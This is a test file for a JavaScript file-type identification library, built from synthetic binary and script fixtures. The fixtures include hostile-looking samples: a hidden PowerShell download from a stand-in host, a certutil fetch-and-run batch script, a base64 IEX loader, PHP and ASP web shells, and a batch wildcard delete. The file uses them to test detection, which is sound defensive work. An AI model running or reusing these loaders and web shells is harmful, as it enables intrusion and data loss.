// File type identification test. Exercises identifyFile / identifyFileReport /
// FILE_TYPES / OPS with fixtures built in this file (no external files).
// Covers: the known bugs (JScript vs batch, DOCTYPE HTML, ReadyToRun machine
// values, source languages, ZIP central directory, gzip / zstd inner type),
// extension mismatch / double extension / RTL names, polyglot / trailing /
// embedded findings and a representative sample of signatures.
// Run: node tests/fileIdentify.test.mjs
import { createServer } from 'vite';
import { webcrypto } from 'crypto';

Object.defineProperty(globalThis, 'crypto', { value: webcrypto, writable: true, configurable: true });
globalThis.window = { crypto: webcrypto };
globalThis.btoa = globalThis.btoa || ((s) => Buffer.from(s, 'binary').toString('base64'));
globalThis.atob = globalThis.atob || ((s) => Buffer.from(s, 'base64').toString('binary'));

const server = await createServer({ server: { middlewareMode: true, hmr: false }, logLevel: 'error' });
const M = await server.ssrLoadModule('./src/lib/binary/fileIdentify.js');
const { gzipSync } = await import('fflate');
const { identifyFile, identifyFileReport, FILE_TYPES, OPS } = M;

let pass = 0, fail = 0;
function ok(name, cond, detail = '') {
  if (cond) { pass++; console.log(`PASS  ${name}`); }
  else { fail++; console.log(`FAIL  ${name}${detail ? '  ' + detail : ''}`); }
}
function eq(name, got, want) {
  ok(name, got === want, got === want ? '' : `\n   want=${JSON.stringify(want)}\n   got =${JSON.stringify(String(got)).slice(0, 300)}`);
}
const id = (bytes, name = '') => identifyFile(bytes, name);
const enc = (s) => new TextEncoder().encode(s);
const hex = (h) => Uint8Array.from(h.replace(/\s+/g, '').match(/../g).map((x) => parseInt(x, 16)));
const cat = (...parts) => {
  const out = new Uint8Array(parts.reduce((a, p) => a + p.length, 0));
  let o = 0;
  for (const p of parts) { out.set(p, o); o += p.length; }
  return out;
};
const le16 = (v) => [v & 0xff, (v >> 8) & 0xff];
const le32 = (v) => [v & 0xff, (v >>> 8) & 0xff, (v >>> 16) & 0xff, (v >>> 24) & 0xff];
const be32 = (v) => [(v >>> 24) & 0xff, (v >>> 16) & 0xff, (v >>> 8) & 0xff, v & 0xff];
let CRC;
function crc32(b) {
  if (!CRC) { CRC = new Uint32Array(256); for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; CRC[n] = c >>> 0; } }
  let c = 0xffffffff;
  for (const x of b) c = CRC[(c ^ x) & 0xff] ^ (c >>> 8);
  return (c ^ 0xffffffff) >>> 0;
}

// ---------------------------------------------------------------------------
// Fixture builders
// ---------------------------------------------------------------------------
function makePE({ machine = 0x8664, pe32 = false, dll = false, clr = false, subsystem = 3, cert = null, size = 0x400, overlay = null } = {}) {
  const b = new Uint8Array(size);
  b[0] = 0x4d; b[1] = 0x5a; b.set(le32(0x40), 0x3c);
  b.set([0x50, 0x45, 0, 0], 0x40);
  const optSize = pe32 ? 0xe0 : 0xf0;
  b.set(le16(machine), 0x44); b.set(le16(1), 0x46); b.set(le16(optSize), 0x54);
  b.set(le16(0x22 | (dll ? 0x2000 : 0)), 0x56);
  const opt = 0x58;
  b.set(le16(pe32 ? 0x10b : 0x20b), opt);
  b.set(le32(0x200), opt + 60); // SizeOfHeaders
  b.set(le16(subsystem), opt + 68);
  const nr = opt + (pe32 ? 92 : 108);
  const dd = opt + (pe32 ? 96 : 112);
  b.set(le32(16), nr);
  if (clr) { b.set(le32(0x1000), dd + 14 * 8); b.set(le32(0x48), dd + 14 * 8 + 4); }
  if (cert) { b.set(le32(cert.off), dd + 4 * 8); b.set(le32(cert.size), dd + 4 * 8 + 4); }
  const sh = opt + optSize;
  b.set(enc('.text'), sh); b.set(le32(0x200), sh + 8); b.set(le32(0x1000), sh + 12); b.set(le32(0x200), sh + 16); b.set(le32(0x200), sh + 20);
  if (clr) b.set(le32(1), 0x200 + 16); // COR20 flags ILONLY at file offset of RVA 0x1000 + 16
  return overlay ? cat(b, overlay) : b;
}

function makeZip(entries, { prefix = null, suffix = null, zip64 = false } = {}) {
  const parts = [];
  const cd = [];
  let off = prefix ? prefix.length : 0;
  for (const e of entries) {
    const name = enc(e.name);
    const data = typeof e.data === 'string' ? enc(e.data) : (e.data || new Uint8Array(0));
    const crc = crc32(data);
    const flags = e.encrypted ? 1 : 0;
    const lh = [0x50, 0x4b, 3, 4, ...le16(20), ...le16(flags), ...le16(0), 0, 0, 0, 0, ...le32(crc), ...le32(data.length), ...le32(data.length), ...le16(name.length), ...le16(0)];
    parts.push(Uint8Array.from(lh), name, data);
    cd.push(Uint8Array.from([0x50, 0x4b, 1, 2, ...le16(20), ...le16(20), ...le16(flags), ...le16(0), 0, 0, 0, 0, ...le32(crc), ...le32(data.length), ...le32(data.length), ...le16(name.length), 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...le32(off)]), name);
    off += lh.length + name.length + data.length;
  }
  const cdStart = off;
  const cdBytes = cat(...cd);
  let tail;
  if (zip64) {
    const z64 = [0x50, 0x4b, 6, 6, ...le32(44), 0, 0, 0, 0, ...le16(45), ...le16(45), ...le32(0), ...le32(0), ...le32(entries.length), 0, 0, 0, 0, ...le32(entries.length), 0, 0, 0, 0, ...le32(cdBytes.length), 0, 0, 0, 0, ...le32(cdStart), 0, 0, 0, 0];
    const loc = [0x50, 0x4b, 6, 7, 0, 0, 0, 0, ...le32(cdStart + cdBytes.length), 0, 0, 0, 0, ...le32(1)];
    const eocd = [0x50, 0x4b, 5, 6, 0, 0, 0, 0, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0, 0];
    tail = Uint8Array.from([...z64, ...loc, ...eocd]);
  } else {
    tail = Uint8Array.from([0x50, 0x4b, 5, 6, 0, 0, 0, 0, ...le16(entries.length), ...le16(entries.length), ...le32(cdBytes.length), ...le32(cdStart), 0, 0]);
  }
  return cat(prefix || new Uint8Array(0), ...parts, cdBytes, tail, suffix || new Uint8Array(0));
}

function makeTar(name, content) {
  const h = new Uint8Array(512);
  h.set(enc(name), 0); h.set(enc('0000644\0'), 100); h.set(enc('0000000\0'), 108); h.set(enc('0000000\0'), 116);
  h.set(enc(content.length.toString(8).padStart(11, '0') + '\0'), 124); h.set(enc('00000000000\0'), 136);
  h[156] = 0x30; h.set(enc('ustar\0'), 257); h.set(enc('00'), 263);
  for (let i = 148; i < 156; i++) h[i] = 32;
  let sum = 0; for (const x of h) sum += x;
  h.set(enc(sum.toString(8).padStart(6, '0') + '\0 '), 148);
  const data = new Uint8Array(Math.ceil(content.length / 512) * 512); data.set(content);
  return cat(h, data, new Uint8Array(1024));
}

function makeOle(names, rootClsid = null) {
  const b = new Uint8Array(512 * 3);
  b.set(hex('d0cf11e0a1b11ae1'), 0); b.set(le16(0x3e), 0x18); b.set(le16(3), 0x1a); b.set(le16(0xfffe), 0x1c); b.set(le16(9), 0x1e); b.set(le16(6), 0x20);
  b.set(le32(1), 0x2c); b.set(le32(1), 0x30); b.set(le32(4096), 0x38); b.set(le32(0xfffffffe), 0x3c); b.set(le32(0xfffffffe), 0x44);
  for (let i = 0; i < 109; i++) b.set(le32(i === 0 ? 0 : 0xffffffff), 0x4c + i * 4);
  const fat = 512;
  for (let i = 0; i < 128; i++) b.set(le32(0xffffffff), fat + i * 4);
  b.set(le32(0xfffffffd), fat); b.set(le32(0xfffffffe), fat + 4);
  const dir = 1024;
  const all = [['Root Entry', 5], ...names];
  all.forEach(([nm, type], i) => {
    const e = dir + i * 128;
    for (let k = 0; k < nm.length; k++) b.set(le16(nm.charCodeAt(k)), e + k * 2);
    b.set(le16((nm.length + 1) * 2), e + 0x40); b[e + 0x42] = type;
    if (i === 0 && rootClsid) b.set(rootClsid, e + 0x50);
  });
  return b;
}

const PNG = cat(hex('89504e470d0a1a0a0000000d4948445200000020000000200806000000737a7af4'), hex('0000000049454e44ae426082'));
const JPEG = cat(hex('ffd8ffe000104a46494600010100000100010000'), hex('ffdb004300' + '01'.repeat(64)), hex('ffd9'));
const MP3_FRAME = (() => { const f = new Uint8Array(417); f.set([0xff, 0xfb, 0x90, 0x64]); return f; })(); // MPEG-1 L3 128 kbps 44.1 kHz, 417 bytes

// ---------------------------------------------------------------------------
// API shape
// ---------------------------------------------------------------------------
{
  const r = id(PNG, 'a.png');
  for (const k of ['family', 'type', 'mime', 'extensions', 'detail', 'how', 'confidence', 'extension', 'mismatch', 'secondary']) ok(`result has field ${k}`, k in r);
  ok('extensions is an array', Array.isArray(r.extensions));
  ok('secondary is an array', Array.isArray(r.secondary));
  eq('extension from file name is lowercase', id(PNG, 'PIC.PNG').extension, 'png');
  ok('FILE_TYPES lists many distinct types', FILE_TYPES.length >= 300, `count ${FILE_TYPES.length}`);
  const fams = new Set(['executable', 'document', 'archive', 'image', 'audio', 'video', 'script', 'text', 'data', 'shortcut', 'email', 'disk', 'certificate', 'font', 'database', 'unknown']);
  ok('FILE_TYPES families are from the documented set', FILE_TYPES.every((t) => fams.has(t.family) && typeof t.type === 'string' && Array.isArray(t.extensions) && typeof t.mime === 'string'));
  ok('FILE_TYPES has no duplicate type names', new Set(FILE_TYPES.map((t) => t.type)).size === FILE_TYPES.length);
  eq('OPS id', OPS[0].id, 'identify_file');
  eq('OPS name', OPS[0].name, 'Identify File Type');
  eq('OPS category', OPS[0].category, 'utility');
  ok('OPS func is the report function', OPS[0].func === identifyFileReport && Array.isArray(OPS[0].params));
  ok('default export is identifyFile', M.default === identifyFile);
  const e = id(new Uint8Array(0), 'empty.dat');
  eq('empty file type', e.type, 'Empty file');
  eq('empty file: no mismatch', e.mismatch, null);
}

// ---------------------------------------------------------------------------
// Known bug 1: JScript loader with "cmd /c" is not batch
// ---------------------------------------------------------------------------
{
  const loader = 'var sh = new ActiveXObject("WScript.Shell");\nvar url = "http://example.invalid/p.exe";\nsh.Run("cmd /c powershell -w hidden -c iwr " + url, 0, false);\nWScript.Quit();\n';
  const r = id(enc(loader), 'loader.js');
  eq('JScript loader language', r.language, 'jscript');
  ok('JScript loader not called batch', !/batch/i.test(r.type), r.type);
  eq('JScript loader under .js: no mismatch', r.mismatch, null);
  const bat = '@echo off\r\nsetlocal\r\nset p=%TEMP%\\x.exe\r\ncertutil -urlcache -split -f http://example.invalid/x.exe %p%\r\nstart "" %p%\r\n';
  eq('real batch file is batch', id(enc(bat), 'run.bat').language, 'batch');
  const ps = '$wc = New-Object System.Net.WebClient\n$d = [System.Convert]::FromBase64String($s)\nIEX ([System.Text.Encoding]::Unicode.GetString($d))\n';
  eq('PowerShell detected', id(enc(ps), 'a.ps1').language, 'powershell');
  eq('VBScript detected', id(enc('Dim sh\nSet sh = CreateObject("WScript.Shell")\nIf 1 = 1 Then\n  sh.Run "calc"\nEnd If\n'), 'a.vbs').language, 'vbscript');
}

// ---------------------------------------------------------------------------
// Known bug 2: HTML with DOCTYPE / comment / BOM is HTML, not JavaScript
// ---------------------------------------------------------------------------
{
  const page = '<!DOCTYPE html>\n<html><head><title>x</title><script>function f(){ document.write("x"); }</script></head><body></body></html>\n';
  const r = id(enc(page), 'page.html');
  eq('DOCTYPE page is HTML', r.id, 'html');
  ok('HTML notes script', /contains script/.test(r.detail), r.detail);
  eq('comment before DOCTYPE still HTML', id(enc('<!-- saved -->\n' + page), 'p.htm').id, 'html');
  eq('BOM before markup still HTML', id(cat(hex('efbbbf'), enc(page)), 'p.html').id, 'html');
  eq('XML with BOM is XML', id(cat(hex('efbbbf'), enc('<?xml version="1.0"?>\n<doc><a>1</a></doc>\n')), 'd.xml').id, 'xml');
  eq('HTA detected', id(enc('<html><head><HTA:APPLICATION ID="x"></head><body></body></html>'), 'a.hta').id, 'hta');
  eq('scheduled task XML', id(enc('<?xml version="1.0"?>\n<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Actions><Exec><Command>calc.exe</Command></Exec></Actions></Task>'), 't.xml').id, 'task_xml');
  eq('SVG detected', id(enc('<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'), 'a.svg').id, 'svg');
}

// ---------------------------------------------------------------------------
// Known bug 3: ReadyToRun machine XOR and .NET (CLR directory)
// ---------------------------------------------------------------------------
{
  const r = id(makePE({ machine: 0xec20, dll: true, clr: true }), 'System.Thing.dll');
  ok('R2R ARM64 decoded', /ARM64/.test(r.type), r.type);
  ok('.NET assembly named', /^\.NET assembly/.test(r.type), r.type);
  eq('dotnet flag', r.dotnet, true);
  ok('R2R explained in how', /XOR Apple/.test(r.how), r.how);
  ok('R2R explained in detail', /ReadyToRun image compiled for Apple/.test(r.detail), r.detail);
  ok('Linux R2R (0x8664 ^ 0x7B79)', /x64/.test(id(makePE({ machine: 0x8664 ^ 0x7b79 })).type));
  const anycpu = id(makePE({ machine: 0x14c, pe32: true, clr: true }), 'a.exe');
  ok('.NET PE32 ILONLY is AnyCPU', /AnyCPU/.test(anycpu.type), anycpu.type);
  const p = id(makePE(), 'a.exe');
  eq('plain PE32+ console exe', p.type, 'PE32+ executable (console, x64)');
  ok('PE how mentions e_lfanew and magic', /e_lfanew 0x40, optional header magic 0x20b/.test(p.how), p.how);
  eq('PE32 DLL', id(makePE({ machine: 0x14c, pe32: true, dll: true, subsystem: 2 })).type, 'PE32 DLL (GUI, x86)');
  ok('EFI application', /EFI application/.test(id(makePE({ subsystem: 10 })).type));
  ok('native driver', /native/.test(id(makePE({ subsystem: 1 })).type));
}

// ---------------------------------------------------------------------------
// Known bug 4: source languages and no mismatch for text vs text extensions
// ---------------------------------------------------------------------------
{
  const srcs = {
    c: '#include <stdio.h>\n#include <stdlib.h>\n\nint main(int argc, char **argv) {\n    char *p = malloc(10);\n    printf("%s\\n", argv[0]);\n    free(p);\n    return 0;\n}\n',
    cpp: '#include <iostream>\n#include <vector>\nnamespace app {\nclass A : public B {\npublic:\n  int f() const { return 1; }\n};\n}\nint main() { std::vector<int> v; std::cout << v.size(); }\n',
    go: 'package main\n\nimport "fmt"\n\nfunc main() {\n\tif err := run(); err != nil {\n\t\tfmt.Println(err)\n\t}\n}\n',
    rust: 'use std::collections::HashMap;\n\nfn main() {\n    let mut m = HashMap::new();\n    m.insert(1, 2);\n    println!("{:?}", m);\n}\n',
    java: 'package app.test;\n\nimport java.util.List;\n\npublic class A {\n    @Override\n    public String toString() { return "a"; }\n    public static void main(String[] args) { System.out.println("x"); }\n}\n',
    csharp: 'using System;\nusing System.IO;\n\nnamespace App\n{\n    public class A\n    {\n        public int X { get; set; }\n        public static void Main() { Console.WriteLine("x"); }\n    }\n}\n',
    python: 'import os\nimport sys\n\ndef main(argv):\n    print(argv)\n\nif __name__ == "__main__":\n    main(sys.argv)\n',
    javascript: 'const fs = require("fs");\nfunction main() {\n  console.log("hi");\n}\nmodule.exports = { main };\n',
  };
  for (const [lang, src] of Object.entries(srcs)) eq(`source language ${lang}`, id(enc(src), 'x').language, lang);
  eq('C source under .h: no mismatch', id(enc(srcs.c), 'x.h').mismatch, null);
  eq('C source under unknown text ext: no mismatch', id(enc(srcs.c), 'x.weird').mismatch, null);
  eq('plain text under .cfg: no mismatch', id(enc('just some words here\nand more words\n'), 'notes.cfg').mismatch, null);
  eq('JSON under .txt: no mismatch', id(enc('{"a": 1, "b": [1, 2]}'), 'data.txt').mismatch, null);
  eq('JSON detected', id(enc('{"a": 1, "b": [1, 2]}'), 'data.json').id, 'json');
  eq('shebang shell', id(enc('#!/bin/bash\necho hi\n'), 'x').id, 'shell');
  eq('Intel HEX', id(enc(':10000000000102030405060708090A0B0C0D0E0F78\n:00000001FF\n'), 'fw.hex').id, 'intel_hex');
  const u16 = new Uint8Array(2 + 'hello world, plain words\n'.length * 2); u16.set([0xff, 0xfe]);
  'hello world, plain words\n'.split('').forEach((c, i) => { u16[2 + i * 2] = c.charCodeAt(0); });
  eq('UTF-16LE encoding reported', id(u16, 'a.txt').textEncoding, 'UTF-16LE');
  const pe = makePE();
  const b64 = btoa(String.fromCharCode(...pe));
  const r = id(enc(b64), 'blob.txt');
  eq('Base64 blob detected', r.id, 'base64');
  ok('Base64 blob decodes to PE', /decodes to PE32\+ executable/.test(r.detail), r.detail);
  ok('PEM certificate', /PEM certificate/.test(id(enc('-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n'), 'c.pem').type));
  eq('email message', id(enc('From: a@example.invalid\nTo: b@example.invalid\nSubject: hi\nDate: Mon, 1 Jan 2024 00:00:00 +0000\n\nbody\n'), 'm.eml').id, 'eml');
}

// ---------------------------------------------------------------------------
// Known bug 5: ZIP central directory, full names, count detail, ZIP64
// ---------------------------------------------------------------------------
{
  const entries = Array.from({ length: 520 }, (_, i) => ({ name: `dir/file${String(i).padStart(4, '0')}.txt`, data: 'x' }));
  entries.push({ name: 'payload.exe', data: 'MZ' });
  const r = id(makeZip(entries), 'big.zip');
  eq('ZIP id', r.id, 'zip');
  eq('all entry names listed (no cap)', r.entries.length, 521);
  ok('last entry present', r.entries.includes('payload.exe'));
  ok('detail is a count', /^521 entries/.test(r.detail) && !/more/.test(r.detail), r.detail);
  ok('risky entry counted', /1 executable, script or shortcut entry/.test(r.detail), r.detail);
  eq('container zip', r.container, 'zip');
  ok('how names the EOCD', /end of central directory/.test(r.how), r.how);
  const z64 = id(makeZip([{ name: 'a.txt', data: 'hello' }], { zip64: true }), 'a.zip');
  eq('ZIP64 entries read', z64.entries && z64.entries[0], 'a.txt');
  ok('ZIP64 noted', /ZIP64/.test(z64.how), z64.how);
  const enc1 = id(makeZip([{ name: 'secret.txt', data: 'abc', encrypted: true }]), 'e.zip');
  ok('encrypted entries reported', enc1.encrypted === true && /encrypted/.test(enc1.detail), enc1.detail);
  const docx = id(makeZip([{ name: '[Content_Types].xml', data: '<Types/>' }, { name: 'word/document.xml', data: '<w/>' }, { name: 'word/vbaProject.bin', data: 'x' }]), 'r.docm');
  ok('OOXML Word with macros', docx.id === 'ooxml_word' && docx.macros === true, docx.type);
  eq('docm extension accepted', docx.mismatch, null);
  eq('container for OOXML', docx.container, 'zip');
  eq('xlsx', id(makeZip([{ name: '[Content_Types].xml', data: '<T/>' }, { name: 'xl/workbook.xml', data: '<w/>' }]), 'b.xlsx').id, 'ooxml_excel');
  eq('APK', id(makeZip([{ name: 'AndroidManifest.xml', data: 'x' }, { name: 'classes.dex', data: 'dex\n035\0' }]), 'a.apk').id, 'apk');
  eq('JAR', id(makeZip([{ name: 'META-INF/MANIFEST.MF', data: 'Manifest-Version: 1.0\n' }]), 'a.jar').id, 'jar');
  const odt = makeZip([{ name: 'mimetype', data: 'application/vnd.oasis.opendocument.text' }, { name: 'content.xml', data: '<x/>' }]);
  ok('ODT from mimetype entry', /OpenDocument text/.test(id(odt, 'a.odt').type));
  eq('EPUB from mimetype entry', id(makeZip([{ name: 'mimetype', data: 'application/epub+zip' }]), 'b.epub').id, 'epub');
  // central directory missing: local header fallback with a warning
  const full = makeZip([{ name: 'one.txt', data: '1' }, { name: 'two.txt', data: '2' }]);
  const cut = full.subarray(0, full.length - 22 - 2 * (46 + 7));
  const rc = id(cut, 'cut.zip');
  ok('truncated ZIP lists local headers', rc.entries && rc.entries.length === 2, JSON.stringify(rc.entries));
  ok('truncated ZIP warns', (rc.warnings || []).some((w) => /no central directory/.test(w)));
  const sfx = id(makeZip([{ name: 'a.txt', data: 'x' }], { prefix: enc('#!/bin/sh\nexit 0\n' + 'x'.repeat(200)) }), 'run.bin');
  eq('ZIP with a prepended stub', sfx.id, 'zip_sfx');
}

// ---------------------------------------------------------------------------
// Known bug 6: gzip FNAME + inner TAR, zstd inner TAR, bzip2/xz by name
// ---------------------------------------------------------------------------
{
  const tar = makeTar('hello.txt', enc('hello tar\n'));
  const tr = id(tar, 'a.tar');
  eq('TAR detected', tr.id, 'tar');
  ok('TAR entry listed', tr.entries && tr.entries[0] === 'hello.txt');
  const gz = gzipSync(tar, { filename: 'bundle.tar', mtime: 0 });
  const g = id(gz, 'bundle.tar.gz');
  eq('gzip of TAR', g.type, 'gzip-compressed TAR archive');
  eq('gzip original name', g.originalName, 'bundle.tar');
  eq('gzip container', g.container, 'gzip');
  const gpe = id(gzipSync(makePE()), 'x.gz');
  ok('gzip of PE named', /gzip-compressed PE32\+ executable/.test(gpe.type), gpe.type);
  const zst = hex('28b52ffd6400273d0200d2420a11a0ab03005c27a1d3ff3a19427ef7ddbb290376126f67279bfbe2a3c53c44db09293d5f86a5144a010a202031b539f2c5780d208079d4f99fb7166429281814c06e125dd135c64f');
  const z = id(zst, 't.tar.zst');
  eq('zstd of TAR', z.type, 'Zstandard-compressed TAR archive');
  eq('zstd container', z.container, 'zstd');
  const bz = cat(enc('BZh9'), hex('314159265359'), new Uint8Array(32));
  ok('bzip2 TAR by name', /bzip2-compressed TAR archive \(by file name\)/.test(id(bz, 'x.tar.bz2').type), id(bz, 'x.tar.bz2').type);
  eq('bzip2 plain', id(bz, 'x.bz2').type, 'bzip2 compressed data');
  const xzHdr = cat(hex('fd377a585a000004'), Uint8Array.from(le32(crc32(hex('0004')))), new Uint8Array(16));
  ok('xz TAR by name', /XZ-compressed TAR archive/.test(id(xzHdr, 'a.txz').type), id(xzHdr, 'a.txz').type);
}

// ---------------------------------------------------------------------------
// Mismatch, double extension, RTL override
// ---------------------------------------------------------------------------
{
  const pe = makePE();
  const r = id(pe, 'invoice.pdf');
  eq('PE named .pdf: high mismatch', r.mismatch && r.mismatch.severity, 'high');
  ok('mismatch title', /\.pdf, content is PE32\+/.test(r.mismatch.title));
  eq('PE named .bin: low mismatch', id(pe, 'update.bin').mismatch && id(pe, 'update.bin').mismatch.severity, 'low');
  eq('PE named .exe: none', id(pe, 'a.exe').mismatch, null);
  eq('script named .jpg: high', id(enc('@echo off\r\nsetlocal\r\ndel /q *.*\r\n'), 'photo.jpg').mismatch.severity, 'high');
  eq('PNG named .gif: low', id(PNG, 'a.gif').mismatch.severity, 'low');
  eq('plain zip named .docx: low', id(makeZip([{ name: 'a.txt', data: 'x' }]), 'a.docx').mismatch.severity, 'low');
  const d = id(pe, 'invoice.pdf.exe');
  ok('double extension', d.doubleExtension && d.doubleExtension.title === 'Double extension: .pdf.exe');
  const bidi = id(pe, 'Invoice‮fdp.exe');
  ok('RTL override flagged', bidi.bidiName && bidi.bidiName.severity === 'high' && /U\+202E/.test(bidi.bidiName.detail), JSON.stringify(bidi.bidiName));
  eq('no bidi flag on normal names', id(pe, 'normal.exe').bidiName, undefined);
}

// ---------------------------------------------------------------------------
// Secondary findings: trailing, polyglot, embedded
// ---------------------------------------------------------------------------
{
  const pe = makePE();
  const pngpe = id(cat(PNG, pe), 'image.png');
  const t = pngpe.secondary.find((s) => s.kind === 'trailing');
  ok('PNG + PE: trailing PE after IEND', t && t.offset === PNG.length && /PE32\+ executable/.test(t.type), JSON.stringify(pngpe.secondary));
  ok('PNG trailing how names IEND', t && /IEND/.test(t.how));
  const zipAfter = makeZip([{ name: 'a.txt', data: 'hi' }]);
  const pz = id(cat(PNG, zipAfter), 'pz.png');
  ok('PNG + ZIP appended: trailing ZIP', pz.secondary.some((s) => s.kind === 'trailing' && /ZIP archive/.test(s.type) && s.offset === PNG.length), JSON.stringify(pz.secondary));
  const sfx = id(makePE({ overlay: makeZip([{ name: 'setup.txt', data: 'x' }]) }), 'installer.exe');
  ok('PE overlay ZIP reported', sfx.secondary.some((s) => s.kind === 'trailing' && /ZIP/.test(s.type) && s.offset === 0x400), JSON.stringify(sfx.secondary));
  ok('PE overlay ZIP noted as self-extracting', /self-extracting/.test(sfx.detail), sfx.detail);
  const signed = id(makePE({ size: 0x500, cert: { off: 0x400, size: 0x100 } }), 'signed.exe');
  eq('certificate table counts as part of the PE (no overlay)', signed.secondary.length, 0);
  const jpgphp = id(cat(JPEG, enc('<?php system($_GET["c"]); ?>\n')), 'a.jpg');
  ok('JPEG + PHP after EOI', jpgphp.secondary.some((s) => s.kind === 'trailing' && /PHP/.test(s.type)), JSON.stringify(jpgphp.secondary));
  const gif = cat(enc('GIF89a/*'), hex('00010000000000002c00000000010001000002003b'), enc('*/=1;alert(1);'));
  const gr = id(gif, 'x.gif');
  ok('GIF/JS polyglot', gr.secondary.some((s) => s.kind === 'polyglot' && s.type === 'JavaScript'), JSON.stringify(gr.secondary));
  const pdf = enc('%PDF-1.4\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n');
  const pr = id(pdf, 'doc.pdf');
  ok('PDF keywords: JavaScript + automatic action', /JavaScript/.test(pr.detail) && /automatic actions/.test(pr.detail), pr.detail);
  const pdfzip = id(cat(pdf, zipAfter), 'pz.pdf');
  ok('PDF + ZIP: ZIP reported after %%EOF', pdfzip.secondary.some((s) => /ZIP archive/.test(s.type)), JSON.stringify(pdfzip.secondary));
  const off = id(cat(enc('garbage prefix '.repeat(4)), pdf), 'late.pdf');
  ok('PDF header not at offset 0', off.id === 'pdf' && /precede the PDF header/.test(off.detail), off.detail);
  const pdfpe = id(cat(pdf.subarray(0, 40), pe, pdf.subarray(40)), 'invoice.pdf');
  ok('PE embedded inside a PDF', pdfpe.secondary.some((s) => s.kind === 'offset' && /PE32\+/.test(s.type) && s.offset === 40), JSON.stringify(pdfpe.secondary));
  const poly = id(cat(JPEG.subarray(0, 20), hex('fffe000b'), enc('%PDF-1.5\n'), JPEG.subarray(20)), 'p.jpg');
  ok('PDF header inside the first 1024 bytes of a JPEG: polyglot', poly.secondary.some((s) => s.kind === 'polyglot' && /PDF/.test(s.type)), JSON.stringify(poly.secondary));
  const pre = id(cat(enc('JUNKJUNKJUNKJUNK'), PNG), 'x.bin');
  ok('known format at a small offset is promoted', pre.id === 'png' && pre.startOffset === 16 && pre.confidence === 'medium', JSON.stringify({ id: pre.id, t: pre.type }));
  const junk = new Uint8Array(300).fill(0x41);
  const er = id(cat(makePE(), junk, hex('526172211a0700cf90730000'), hex('0d00000000000000'), junk), 'x.exe');
  ok('embedded RAR4 with a valid main header CRC is found', er.secondary.some((f) => /RAR archive \(version 4\)/.test(f.type)), JSON.stringify(er.secondary));
  const fake = id(cat(makePE(), junk, enc('Rar!\x1a\x07\x00'), junk), 'y.exe');
  ok('RAR signature constant without a valid header is ignored', !fake.secondary.some((f) => /RAR/.test(f.type)), JSON.stringify(fake.secondary));
  const asp = id(enc('<%\r\nSet sh = Server.CreateObject("WScript.Shell")\r\nsh.Run Request("c")\r\n%>\r\n'), 'upfile.rar');
  ok('ASP web shell named .rar: high mismatch', asp.id === 'server_page' && asp.mismatch && asp.mismatch.severity === 'high', `${asp.id} ${JSON.stringify(asp.mismatch)}`);
  // random data: no junk hits
  let s = 12345;
  const rnd = new Uint8Array(400000);
  for (let i = 0; i < rnd.length; i++) { s = (Math.imul(s, 1103515245) + 12345) >>> 0; rnd[i] = s >>> 24; }
  const rr = id(rnd, 'random.bin');
  eq('random data is unknown', rr.id, 'unknown');
  eq('random data: no secondary findings', rr.secondary.length, 0);
}

// ---------------------------------------------------------------------------
// Representative signatures
// ---------------------------------------------------------------------------
{
  const T = (name, bytes, idWant, fname = '') => {
    const r = id(bytes, fname);
    ok(`signature ${name}`, r.id === idWant, `got ${r.id} (${r.type})`);
    return r;
  };
  const elf = new Uint8Array(64); elf.set([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0]); elf.set(le16(2), 16); elf.set(le16(62), 18); elf.set(le16(64), 52); elf.set(le16(56), 54);
  ok('ELF type text', /ELF 64-bit LSB executable \(x86-64\)/.test(T('ELF exec', elf, 'elf').type));
  const so = elf.slice(); so.set(le16(3), 16); T('ELF shared object (no interpreter)', so, 'elf_so');
  const macho = new Uint8Array(64); macho.set(hex('cffaedfe0c00000100000000020000000000000000000000'));
  ok('Mach-O ARM64 executable', /Mach-O 64-bit executable \(ARM64\)/.test(T('Mach-O', macho, 'macho').type));
  const fat = new Uint8Array(0x2000); fat.set(hex('cafebabe00000002')); fat.set(hex('01000007000000030000100000000040' + '0000000c'), 8); fat.set(hex('0100000c000000000000110000000040' + '0000000c'), 28);
  T('Mach-O universal', fat, 'macho_fat');
  const cls = hex('cafebabe00000034001d0a0006000f09'); ok('Java class version', /Java 8/.test(T('Java class', cls, 'java_class').type));
  T('DEX', cat(enc('dex\n035\0'), new Uint8Array(100)), 'dex');
  T('WebAssembly', hex('0061736d01000000'), 'wasm');
  ok('Python 3.12 pyc', /Python 3\.12/.test(T('pyc', cat(hex('cb0d0d0a00000000'), new Uint8Array(8), hex('e3000000')), 'pyc').type));
  T('Lua bytecode', cat(hex('1b4c7561540019930d0a1a0a'), new Uint8Array(8)), 'lua_bc');
  T('pcapng is not pyc', cat(hex('0a0d0d0a1c0000004d3c2b1a01000000ffffffffffffffff1c000000'), new Uint8Array(8)), 'pcapng');
  T('pcap', cat(hex('d4c3b2a1020004000000000000000000ffff000001000000')), 'pcap');
  T('PDF', enc('%PDF-1.7\n%%EOF\n'), 'pdf');
  T('RTF', enc('{\\rtf1\\ansi hello}'), 'rtf');
  const r = T('RTF non-standard header', enc('{\\rt\\objdata 0102}'), 'rtf');
  ok('RTF objdata noted', /embedded OLE object/.test(r.detail));
  const doc = T('OLE Word with macros', makeOle([['WordDocument', 2], ['Macros', 1], ['VBA', 1]]), 'doc');
  ok('OLE macros flag', doc.macros === true && doc.container === 'ole');
  T('OLE MSI by root CLSID', makeOle([['x', 2]], hex('84100c0000000000c000000000000046')), 'msi');
  T('OLE Outlook message', makeOle([['__properties_version1.0', 2], ['__substg1.0_0037001F', 2]]), 'msg');
  T('OLE encrypted OOXML', makeOle([['EncryptedPackage', 2], ['EncryptionInfo', 2]]), 'ole_encrypted');
